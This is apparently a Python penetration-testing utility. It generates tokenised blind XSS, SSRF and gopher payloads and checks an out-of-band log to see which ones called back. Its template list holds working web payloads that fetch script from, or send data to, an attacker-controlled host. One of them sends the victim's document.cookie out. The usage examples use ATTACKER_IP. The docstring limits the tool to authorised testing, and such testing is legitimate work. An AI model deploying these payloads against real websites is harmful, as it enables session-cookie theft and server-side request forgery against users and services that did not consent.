#!/usr/bin/env python3
"""
plm.py — tiny payload/token bookkeeper (the "PayloadMagic" idea, done thin).

It does NOT try to be an XSS/SQLi engine (use dalfox/sqlmap for that). It does
one useful job: stamp each payload with a UNIQUE token, record the mapping, and
later tell you which tokens fired by scanning an OOB log (oob.py or interactsh).

    generate  -> print ready-to-paste payloads, each carrying a unique token,
                 and append token->payload mapping to payloads.jsonl
    find      -> scan an OOB log for known tokens and report which ones fired

Examples:
    python3 plm.py generate -t xss  --host ATTACKER_IP:8000 --target http://app/login
    python3 plm.py generate -t ssrf --host ATTACKER_IP:8000
    python3 plm.py find --log oob.log
    python3 plm.py find --uid 9f3a1c2b7e44

Authorised testing only.
"""
import argparse
import datetime
import json
import os
import secrets

MAP_DEFAULT = "payloads.jsonl"

# {host} = your listener host:port, {token} = the unique per-payload token.
TEMPLATES = {
    "xss": [
        '"><script src=http://{host}/{token}.js></script>',
        '"><script>new Image().src="http://{host}/{token}?c="+document.cookie</script>',
        "'><svg onload=fetch('http://{host}/{token}')>",
        '{{"><img src=x onerror=fetch(`http://{host}/{token}`)>}}',
    ],
    "ssrf": [
        "http://{host}/{token}",
        "http://{host}/{token}#.trusted.local",
        "gopher://{host}/_{token}",
    ],
    # generic blind callback to embed by hand in any field / header
    "blind": [
        "http://{host}/{token}",
    ],
}


def gen_token():
    return secrets.token_hex(6)  # 12 hex chars, short enough to paste/grep


def cmd_generate(args):
    tpls = TEMPLATES.get(args.type)
    if not tpls:
        raise SystemExit(f"[!] unknown type '{args.type}'. choose from: {', '.join(TEMPLATES)}")
    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    rows = []
    print(f"# {args.type} payloads (host={args.host})")
    for tpl in tpls:
        token = gen_token()
        payload = tpl.format(host=args.host, token=token)
        rows.append({"token": token, "type": args.type, "payload": payload,
                     "target": args.target or "", "ts": ts, "fired": False})
        print(f"[{token}] {payload}")
    with open(args.map, "a", encoding="utf-8") as fh:
        for r in rows:
            fh.write(json.dumps(r) + "\n")
    print(f"\n[+] {len(rows)} payloads recorded in {args.map}")


def load_map(path):
    if not os.path.exists(path):
        raise SystemExit(f"[!] mapping file {path} not found (run 'generate' first)")
    rows = []
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if line:
                rows.append(json.loads(line))
    return rows


def cmd_find(args):
    rows = load_map(args.map)
    if args.uid:
        rows = [r for r in rows if r["token"] == args.uid]
        if not rows:
            raise SystemExit(f"[!] token {args.uid} not in {args.map}")
    log = ""
    if os.path.exists(args.log):
        with open(args.log, encoding="utf-8", errors="replace") as fh:
            log = fh.read()
    else:
        print(f"[i] log {args.log} not found — reporting from mapping only")

    hits, misses = [], []
    for r in rows:
        (hits if r["token"] in log else misses).append(r)

    print(f"== FIRED ({len(hits)}) ==")
    for r in hits:
        print(f"  [{r['token']}] {r['type']}: {r['payload']}")
        if r["target"]:
            print(f"      target: {r['target']}")
    print(f"== not seen ({len(misses)}) ==")
    for r in misses:
        print(f"  [{r['token']}] {r['type']}: {r['payload']}")


def main():
    ap = argparse.ArgumentParser(description="thin payload/token bookkeeper")
    sub = ap.add_subparsers(dest="cmd", required=True)

    g = sub.add_parser("generate", help="emit tokenised payloads + record mapping")
    g.add_argument("-t", "--type", required=True, help=f"one of: {', '.join(TEMPLATES)}")
    g.add_argument("--host", required=True, help="your listener host:port, e.g. ATTACKER_IP:8000")
    g.add_argument("--target", default="", help="optional note: where you deployed it")
    g.add_argument("--map", default=MAP_DEFAULT)
    g.set_defaults(func=cmd_generate)

    f = sub.add_parser("find", help="scan an OOB log for fired tokens")
    f.add_argument("--log", default="oob.log", help="OOB log to scan (oob.py / interactsh)")
    f.add_argument("--uid", help="check a single token")
    f.add_argument("--map", default=MAP_DEFAULT)
    f.set_defaults(func=cmd_find)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
